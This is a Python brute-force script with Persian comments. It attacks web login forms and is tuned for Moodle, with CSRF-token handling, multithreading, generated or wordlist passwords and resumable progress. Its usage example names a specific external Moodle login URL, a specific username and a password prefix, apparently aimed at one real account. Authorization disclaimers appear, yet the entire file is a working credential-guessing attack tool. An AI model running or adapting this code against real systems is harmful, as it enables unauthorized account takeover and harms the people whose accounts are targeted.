#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
weblogin_bruteforce.py — ابزار تست قدرت رمز عبور روی فرم ورود (شبیه hydra -l/-P http-post-form)

این ابزار فقط برای تست روی سامانه‌هایی است که خودتان مالک آن‌ها هستید یا
اجازه‌ی کتبی تست نفوذ از صاحب آن‌ها دارید. استفاده بدون اجازه، جرم است.

نمونه استفاده:
    python3 weblogin_bruteforce.py \
        --target https://m1.mofidlms.com/login/index.php \
        --user u451149 \
        --prefix 'P@ss015' --digits 7 \
        --success-string 'My courses' \
        --fail-string 'Invalid login' \
        --threads 8 --delay 0.2

همچنین می‌توانید به‌جای تولید ترکیبات عددی، فایل لیست رمز بدهید:
    python3 weblogin_bruteforce.py --target URL --user U --pass-file wordlist.txt ...
"""

import argparse
import http.cookiejar
import itertools
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlencode

try:
    import requests
    from requests.adapters import HTTPAdapter
except ImportError:
    sys.exit("نیاز به کتابخانه requests است:  pip install requests")

try:
    import urllib3

    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


# ---------------------------------------------------------------------------
# کلاینت سریع: یک Session با connection pooling + keep-alive برای هر ترد.
# توکن CSRF تا زمانی که معتبر است کش می‌شود؛ فقط هنگام «نامعتبر بودن توکن»
# دوباره صفحه‌ی ورود گرفته می‌شود (به‌جای یک GET اضافه برای هر رمز).
# ---------------------------------------------------------------------------
class LoginClient:
    def __init__(self, args):
        self.args = args
        self.tls = not args.no_verify_tls
        self.s = requests.Session()
        self.s.headers.update({
            "User-Agent": args.user_agent,
            "Accept-Language": "en-US,en;q=0.9",
        })
        pool = max(args.threads, 4)
        adapter = HTTPAdapter(pool_connections=pool, pool_maxsize=pool)
        self.s.mount("http://", adapter)
        self.s.mount("https://", adapter)
        self._token = None
        self._token_lock = threading.Lock()
        self._re = re.compile(
            r'name=["\']%s["\'][^>]*value=["\']([^"\']+)["\']' % re.escape(args.csrf_field)
            if args.csrf_field else r'(?!x)x'
        )
        self._re2 = re.compile(
            r'value=["\']([^"\']+)["\'][^>]*name=["\']%s["\']' % re.escape(args.csrf_field)
            if args.csrf_field else r'(?!x)x'
        )

    def _fetch_token(self):
        try:
            r = self.s.get(self.args.target, timeout=self.args.timeout, verify=self.tls)
            m = self._re.search(r.text) or self._re2.search(r.text)
            self._token = m.group(1) if m else ""
        except requests.RequestException:
            pass
        return self._token

    def token(self):
        with self._token_lock:
            if self._token is None:
                self._fetch_token()
            return self._token

    def invalidate_token(self):
        with self._token_lock:
            self._token = None

    @staticmethod
    def _looks_like_bad_token(body):
        low = body.lower()
        return ("invalid token" in low or "sesskey" in low and "invalid" in low
                or "tokendisabled" in low or "invalidlogintoken" in low)

    def attempt(self, username, password):
        """یک تلاش لاگین. برمی‌گرداند: (status, info, password) با status ∈ OK/MAYBE/FAIL/ERROR"""
        a = self.args
        base = {a.user_field: username, a.pass_field: password}
        if a.extra:
            for pair in a.extra:
                k, _, v = pair.partition("=")
                base[k] = v

        for retry in range(2):
            data = dict(base)
            if a.csrf_field:
                tok = self.token()
                if tok:
                    data[a.csrf_field] = tok
            try:
                r = self.s.post(a.target, data=data, timeout=a.timeout,
                                allow_redirects=True, verify=self.tls)
            except requests.RequestException as e:
                return ("ERROR", str(e), password)

            body = r.text

            # Moodle وقتی IP قفل شده یا توکن نامعتبر است پیام مشخصی می‌دهد؛
            # اگر توکن نامعتبر بود، یکی‌بار توکن تازه بگیر و همین رمز را دوباره بزن.
            if a.csrf_field and retry == 0 and self._looks_like_bad_token(body):
                self.invalidate_token()
                continue
            break

        # معیارهای تشخیص موفقیت/شکست
        # نکته: در Moodle حتی پاسخ ناموفق هم به index.php?loginredirect=1 ریدایرکت می‌شود،
        # پس تنها راه مطمئن، بررسی متن خطا/موفقیت در بدنه‌ی پاسخ است.
        if a.success_regex and re.search(a.success_regex, body):
            return ("OK", "regex matched", password)
        if a.success_string and a.success_string in body:
            return ("OK", "success-string matched", password)
        if a.fail_string and a.fail_string in body:
            return ("FAIL", None, password)

        if not a.success_string and not a.success_regex and not a.fail_string:
            # حدس خودکار بر اساس الگوهای رایج Moodle/وب اپ‌ها
            fail_markers = [
                "errormessage", "Invalid login", "Incorrect username or password",
                "usernamepolicyerror", "Invalid character in username",
                "Cookies are not enabled", "You have exceeded the maximum number",
            ]
            ok_markers = ["Log out", "logout_link", "My courses", "usermenu"]
            if any(m in body for m in fail_markers):
                return ("FAIL", None, password)
            if any(m in body for m in ok_markers):
                return ("MAYBE", "auto-detected success markers; verify manually", password)
        return ("FAIL", None, password)


def generate_passwords(prefix, suffix_digits, start=None, end=None, custom_charset=None):
    """رمزها را به شکل prefix + ترکیب تولید می‌کند."""
    if custom_charset:
        alphabet = custom_charset
        length = suffix_digits
    else:
        alphabet = "0123456789"
        length = suffix_digits

    for combo in itertools.product(alphabet, repeat=length):
        yield prefix + "".join(combo)


def main():
    p = argparse.ArgumentParser(description="Brute-force tester for login forms (authorized use only)")
    p.add_argument("--target", required=True, help="URL فرم ورود (POST endpoint)")
    p.add_argument("--user", required=True, help="نام کاربری")
    p.add_argument("--prefix", default="", help="پیش‌وند ثابت رمز (مثلاً P@ss015)")
    p.add_argument("--digits", type=int, default=0, help="تعداد رقم‌های متغیر انتهایی")
    p.add_argument("--charset", default=None, help="کاراکترهای متغیر به‌جای ارقام (پیش‌فرض 0-9)")
    p.add_argument("--pass-file", default=None, help="فایل لیست رمز عبور (هر خط یک رمز)")
    p.add_argument("--user-field", default="username")
    p.add_argument("--pass-field", default="password")
    p.add_argument("--csrf-field", default="logintoken", help="نام فیلد CSRF؛ خالی بگذارید اگر نیست")
    p.add_argument("--extra", action="append", help="فیلد اضافه به شکل key=value (قابل تکرار)")
    p.add_argument("--success-string", default=None, help="رشته‌ای که فقط پس از ورود موفق در پاسخ هست")
    p.add_argument("--fail-string", default=None, help="رشته‌ای که فقط پس از ورود ناموفق در پاسخ هست")
    p.add_argument("--success-regex", default=None, help="عبارت منظم برای تشخیص موفقیت")
    p.add_argument("--threads", type=int, default=4)
    p.add_argument("--delay", type=float, default=0.0, help="فاصله‌ی زمانی بین درخواست‌ها بر حسب ثانیه")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--max-attempts", type=int, default=0, help="حداکثر تعداد تلاش (0 = نامحدود)")
    p.add_argument("--resume-file", default=".bruteforce_progress", help="فایل ادامه‌ی کار")
    p.add_argument("--no-resume", action="store_true", help="شروع از ابتدا (بدون ادامه)")
    p.add_argument("--no-verify-tls", action="store_true", help="رد کردن بررسی گواهی TLS")
    p.add_argument("--user-agent", default="Mozilla/5.0 (X11; Linux x86_64) BruteTester/1.0")
    args = p.parse_args()

    if not args.pass_file and args.digits <= 0 and not args.charset:
        p.error("یا --pass-file بدهید یا --digits/--charset")

    digits = args.digits if args.digits > 0 else 0
    total = None
    if not args.pass_file and (args.charset is None):
        total = 10 ** digits

    # --- ادامه‌ی کار (resume): شمارنده‌ی ترکیبات تولیدشده تا آخرین اجرا ---
    skip = 0
    if args.resume_file and not args.no_resume:
        try:
            with open(args.resume_file, encoding="utf-8") as f:
                skip = int(f.read().strip() or 0)
            if skip:
                print(f"[*] Resume: skipping first {skip} already-tried combinations")
        except FileNotFoundError:
            pass

    def gen():
        n = 0
        if args.pass_file:
            with open(args.pass_file, encoding="utf-8", errors="ignore") as f:
                for line in f:
                    pw = line.strip()
                    if pw:
                        n += 1
                        if n > skip:
                            yield pw
        else:
            for pw in generate_passwords(args.prefix, digits, custom_charset=args.charset):
                n += 1
                if n > skip:
                    yield pw

    def save_progress(count):
        if args.resume_file:
            try:
                with open(args.resume_file, "w", encoding="utf-8") as f:
                    f.write(str(skip + count))
            except OSError:
                pass

    print(f"[*] Target : {args.target}")
    print(f"[*] User   : {args.user}")
    if total:
        print(f"[*] Space  : {total} combinations ({args.prefix!r} + {digits} digits)")
    print("[!] هشدار: فقط روی سامانه‌ای که مالک آن هستید یا اجازه دارید اجرا کنید.\n")

    # هر ترد کلاینت اختصاصی خودش را دارد: keep-alive + connection pooling + توکن کش‌شده
    clients = [LoginClient(args) for _ in range(max(1, args.threads))]
    found = None
    stop = threading.Event()
    tried = 0
    errors = 0
    t0 = time.time()

    def work(client, pw):
        if args.delay:
            time.sleep(args.delay)
        return client.attempt(args.user, pw)

    with ThreadPoolExecutor(max_workers=args.threads) as ex:
        ci = 0
        batch = []

        def run_batch(batch):
            """اجرای یک دسته؛ فقط تلاش‌های قطعی (FAIL/OK/MAYBE) شمرده می‌شوند."""
            nonlocal tried, errors, found, ci
            futures = []
            for b in batch:
                futures.append(ex.submit(work, clients[ci % len(clients)], b))
                ci += 1
            definite = 0
            for fut in as_completed(futures):
                status, info, pwd = fut.result()
                if status == "ERROR":
                    errors += 1
                    continue          # خطای شبکه = تلاش قطعی نیست؛ بعداً دوباره تست می‌شود
                tried += 1
                definite += 1
                if status in ("OK", "MAYBE"):
                    found = (pwd, status, info)
                    stop.set()
            return definite

        for pw in gen():
            if stop.is_set():
                break
            batch.append(pw)
            if len(batch) >= args.threads * 8:
                run_batch(batch)
                batch = []
                save_progress(tried)
                rate = tried / max(time.time() - t0, 1e-9)
                eta = (total - skip - tried) / rate if (total and rate > 0) else None
                line = f"\r[-] tried {tried}" + (f"/{total - skip}" if total else "")
                line += f" ({rate:.1f}/s"
                if eta is not None:
                    h, m = int(eta // 3600), int(eta % 3600 // 60)
                    line += f", ETA ~{h}h{m:02d}m"
                if errors:
                    line += f", errors {errors}"
                line += ")      "
                print(line, end="", flush=True)
                if stop.is_set() or (args.max_attempts and tried >= args.max_attempts):
                    break
        if not stop.is_set() and batch:
            run_batch(batch)

    save_progress(tried)
    print("\n")
    if found:
        pwd, status, info = found
        print("=" * 50)
        print(f"[+] PASSWORD FOUND: {pwd}")
        print(f"[+] Status: {status} | {info}")
        print("=" * 50)
        if args.resume_file:
            try:
                import os
                os.remove(args.resume_file)
            except OSError:
                pass
    else:
        print(f"[-] No match after {tried} attempts ({errors} network errors).")
        print(f"[*] Progress saved to {args.resume_file} — rerun the same command to continue.")


if __name__ == "__main__":
    main()
